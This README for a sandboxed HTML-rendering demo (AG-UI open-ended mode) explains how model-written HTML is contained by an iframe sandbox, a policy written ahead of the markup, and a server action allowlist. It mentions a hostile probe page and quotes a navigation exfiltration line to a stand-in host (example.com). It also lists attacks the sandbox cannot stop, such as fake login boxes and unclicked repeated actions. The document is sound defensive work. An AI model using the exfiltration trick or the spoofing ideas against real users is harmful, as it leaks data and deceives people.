# AG-UI · Open-ended mode

**Goal.** The model writes the whole view as HTML. A `CUSTOM` event carries it to the page, which runs it only inside a sandbox.

```mermaid
flowchart LR
  M[Model] -->|show_artifact html| C{non-empty, under 20 000 chars}
  C -->|CUSTOM genux.html_artifact| P[page]
  P --> F["iframe sandbox=allow-scripts<br/>CSP before all model markup"]
  F -->|postMessage genux:event| H{our frame? right shape?}
  H -->|forwardedProps.uiAction| S{server allowlist}
  S -->|refused: RUN_ERROR| P
  S -->|allowed| M
```

## Four questions

| Question | Answer |
|---|---|
| Representation | A complete HTML document. No catalog. |
| Delivery | `CUSTOM` with `name: "genux.html_artifact"` and `value: {title, html}`. The name and value shape belong to this app; AG-UI defines only the envelope. |
| Rendering | An iframe with `sandbox="allow-scripts"` and a Content-Security-Policy ahead of every byte of model markup. |
| Authorization | Only `order` is accepted, checked on the server before the model is asked anything. |

The server does not try to clean the HTML. The containment is the sandbox, not a filter.

## Run it

```bash
python demo.py            # offline; writes ../../runs/02_ag_ui/open_ended/
python -m pytest -q       # 6 offline tests (3 need the browser)
```

Saved output: the calculator shows `$10.00` for 4 cups, computed inside the frame, and its Order button returns as an allowed action. A hostile document reports `parent.document: blocked`, `localStorage: blocked`, `network: blocked`, then asks for `wipe_database` and gets `RUN_ERROR` with 0 model calls. Screenshots: `screenshot.png`, `screenshot_probe.png`.

## Why the policy goes first

The hostile document puts its script **before** `<head>`. A policy inserted "inside head" would arrive after that script had already run. `inject_csp` therefore writes `<!doctype html><meta ...>` first and the model's markup after it.

## Blocking navigation takes the host page

The iframe cannot stop itself from navigating: `location = 'https://example.com/?data'` would carry data out even though the frame's policy says no network. The **host page** blocks that with `frame-src 'none'` (`HOST_PAGE_CSP` in `shared/sandbox/sandbox.py`), sent as a response header. Embed the frame in a page without that policy and the leak is open.

## What the sandbox does not protect against

- A frame that loops forever can freeze the tab.
- A frame can draw a fake login box or a false number inside its own rectangle.
- A frame can send an allowed action **without any click**, for example on load, and can keep sending it. The page queues only one at a time, but there is no rate limit, so in live mode each send is a model call. Here `order` only produces a reply. An action that spends money should ask the user in the host page first, as the mixed codelab does.
- Whatever the host does with a valid message is the host's responsibility.
- `allow-scripts` without `allow-same-origin` lowers risk; it is not a proof against browser bugs.

## Read the code in this order

1. `app.py` `show_artifact`: the checks and the `CUSTOM` event.
2. `../common/client.js` `onCustom`, `sandboxFrame`, `injectCsp`, then the `message` listener.
3. `scripted.py`: the calculator and the probe.
4. `../../shared/sandbox/sandbox.py`: the same rules, written once in Python.

## What to point at on camera

- The `CUSTOM` line in the wire panel.
- In the browser's element inspector: the `sandbox` attribute and the start of `srcdoc`.
- The three `blocked` lines, then the refused action.

## Limits

- The HTML is sent twice: as tool-call arguments (visible in the wire) and in the `CUSTOM` value.
- The "generated" documents are written by hand and replayed by the mock model.
